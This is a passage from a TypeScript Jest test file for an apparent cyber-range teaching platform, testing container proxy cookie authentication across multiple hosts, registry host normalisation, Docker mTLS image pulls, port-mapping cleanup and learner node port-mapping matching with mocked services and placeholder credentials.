      cloudWorkspaceId: OS_SCOPE.cloudWorkspaceId,
      hostKey: 'host-1',
      leaseKind: 'range_hybrid',
      instanceId: 'range-multi-1',
      ownerUserId: 'learner-1',
      status: 'active',
      externalAccess: {},
      deploymentDetails: {
        nodeExternalAccess: {
          'node-a': { mode: 'http_proxy', nodeKey: 'node-a', upstreamUrl: 'http://10.90.0.11:30011' },
        },
        deployments: [{ nodeKey: 'node-a', containerId: 'ctr-a' }],
      },
    };
    const host2Lease = {
      id: 'lease-h2',
      cloudWorkspaceId: OS_SCOPE.cloudWorkspaceId,
      hostKey: 'host-2',
      leaseKind: 'range_hybrid',
      instanceId: 'range-multi-1',
      ownerUserId: 'learner-1',
      status: 'active',
      externalAccess: {},
      deploymentDetails: {
        nodeExternalAccess: {
          'node-b': { mode: 'http_proxy', nodeKey: 'node-b', upstreamUrl: 'http://10.90.0.12:30012' },
        },
        deployments: [{ nodeKey: 'node-b', containerId: 'ctr-b' }],
      },
    };
    const headers: Record<string, string> = {};
    const multiCtrl = new ContainerHostBootstrapController(
      new HostBootstrapTokenService({ tokenSecret: 'b'.repeat(40) }),
      proxyAuth,
      {
        // host-2 is newest (returned by findActiveLeaseByInstanceId), while node-a lives on host-1
        listLeases: jest.fn(async () => [host2Lease, host1Lease]),
        findActiveLeaseByInstanceId: jest.fn(async () => host2Lease),
      } as any,
      {
        platformUser: { findUnique: jest.fn(async () => ({ id: 'learner-1', role: 'user', status: 'active', isPlatformManager: false, cloudWorkspaceId: OS_SCOPE.cloudWorkspaceId })) },
        rangeInstance: { findUnique: jest.fn(async () => null) },
      } as any,
    );
    const nodeACookie = proxyAuth.issueProxyCookieToken({
      userId: 'learner-1',
      workspaceId: OS_SCOPE.cloudWorkspaceId,
      instanceId: 'range-multi-1',
      nodeKey: 'node-a',
      ttlSeconds: 60,
    });
    const res = await multiCtrl.verifyContainerProxyAuth(
      '/container-proxy/range-multi-1/',
      `${CONTAINER_PROXY_COOKIE_NAME}=${nodeACookie.token}`,
      undefined,
      undefined,
      { setHeader: (k: string, v: string) => { headers[k] = v; } } as any,
    );
    expect(res.upstream).toBe('10.90.0.11:30011');
    expect(headers['X-Container-Upstream']).toBe('10.90.0.11:30011');

    // P1-2: Explicit :443 normalization matches without stripping :80
    expect(normalizeRegistryHostForMatch('https://Harbor.Example.COM:443')).toBe('harbor.example.com');
    expect(normalizeRegistryHostForMatch('harbor.example.com:443')).toBe('harbor.example.com');
    expect(normalizeRegistryHostForMatch('harbor.example.com:80')).toBe('harbor.example.com:80');

    const sentHeaders: Array<Record<string, string>> = [];
    const client = new DockerMtlsClient({
      endpoint: 'https://127.0.0.1:2376',
      caCertPem: '-----BEGIN CERTIFICATE-----\nca\n-----END CERTIFICATE-----',
      clientCertPem: '-----BEGIN CERTIFICATE-----\ncert\n-----END CERTIFICATE-----',
      clientKeyPem: '-----BEGIN PRIVATE KEY-----\nkey\n-----END PRIVATE KEY-----',
      privateRegistryPullHost: 'harbor.example.com:443',
    });
    jest.spyOn(client as any, 'requestRaw').mockImplementation(async (_m: unknown, _p: unknown, opts: any) => {
      sentHeaders.push(opts?.headers ?? {});
      return { statusCode: 200, headers: {}, body: '' };
    });
    await client.pullImage('harbor.example.com/lab/app:v1', {
      serveraddress: 'harbor.example.com:443',
      username: 'robot',
      password: 'secret',
    });
    await client.pullImage('harbor.example.com:80/lab/app:v1', {
      serveraddress: 'harbor.example.com:443',
      username: 'robot',
      password: 'secret',
    });
    expect(sentHeaders[0]?.['X-Registry-Auth']).toBeTruthy();
    expect(sentHeaders[1]?.['X-Registry-Auth']).toBeUndefined();

    // P1-4: cleanupRangeContainers with preserveVmPortMappings=true does NOT call releaseAllMappingsForResourceId
    const releaseAll = jest.fn(async () => ({ releasedCount: 0 }));
    const releaseScoped = jest.fn(async () => ({ releasedCount: 1 }));
    const persistence = new ContainerHostPoolPersistenceService(
      {
        containerHostPoolNode: { findMany: jest.fn(async () => []), updateMany: jest.fn(async () => ({ count: 0 })) },
        containerHostLease: { findMany: jest.fn(async () => []), updateMany: jest.fn(async () => ({ count: 1 })) },
      } as any,
      undefined,
      {
        releaseAllMappingsForResourceId: releaseAll,
        releaseMappingsForResource: releaseScoped,
      } as any,
    );
    await persistence.cleanupRangeContainers({
      rangeInstanceId: 'range-upd-1',
      cloudWorkspaceId: OS_SCOPE.cloudWorkspaceId,
      account: { defaultRegion: 'RegionOne' } as any,
      preserveVmPortMappings: true,
      resources: [],
    });
    expect(releaseAll).not.toHaveBeenCalled();
    expect(releaseScoped).toHaveBeenCalledWith(OS_SCOPE.cloudWorkspaceId, 'single_container', 'range-upd-1');

    // P1-6: web does NOT match dnat-web-admin-80 or internal-web
    const portMappingsStub = {
      resolveWorkspaceAccessConfig: jest.fn(async () => ({ targetAccessMode: 'platform_port_mapping' })),
      listActiveMappingsForResources: jest.fn(async () => new Map([
        ['range-collision-1', [
          { nodeKey: 'dnat-web-80', protocol: 'tcp', targetPort: 80, publicPort: 30080, publicHost: 'ingress.local' },
          { nodeKey: 'dnat-web-tcp-80', protocol: 'tcp', targetPort: 80, publicPort: 30081, publicHost: 'ingress.local' },
          { nodeKey: 'dnat-web-admin-80', protocol: 'tcp', targetPort: 80, publicPort: 30082, publicHost: 'ingress.local' },
          { nodeKey: 'internal-web', protocol: 'tcp', targetPort: 80, publicPort: 30083, publicHost: 'ingress.local' },
        ]],
      ])),
    };
    const collisionSvc = new TeachingInstancesService(
      { rangeInstance: { findUnique: jest.fn(async () => ({ runtimeTopologyGraph: null })) } } as any,
      {} as any,
      {} as any,
      undefined,
      undefined,
      undefined,
      undefined,
      undefined,
      undefined,
      portMappingsStub as any,
    );
    const projected = await (collisionSvc as any).projectLearnerRangeNodes(
      { adminUser: { id: 'learner-1', role: 'user', isPlatformManager: false } } as any,
      { type: 'attempt', attemptId: 'att-1' },
      {
        eligibility: { workspaceId: OS_SCOPE.cloudWorkspaceId, userId: 'learner-1' },
        configuration: {
          source: { cloudAccountContextId: 'ctx-1', cloudAccountUid: 'uid-1', regionId: 'r1', zoneId: 'z1', provider: 'openstack' },
          nodes: [{ key: 'web', name: 'Web', kind: 'vm', ports: [80] }],
        },
        rows: [{
          id: 'range-collision-1',
          cloudWorkspaceId: OS_SCOPE.cloudWorkspaceId,
          cloudProvider: 'openstack',
          status: 'running',
          name: 'Collision Check',
          updatedAt: new Date(),
          expiresAt: new Date(Date.now() + 60_000),
          resourceSummary: { executionContext: {} },
          provisionJobs: [],
          singleInstanceConfig: null,
        }],
        busy: new Set(),
        pendingNodeActions: [],
      },
    );
    expect(projected[0].platformPortMappings.map((m: any) => m.nodeKey)).toEqual([
      'dnat-web-80',
      'dnat-web-tcp-80',
    ]);
  });
});
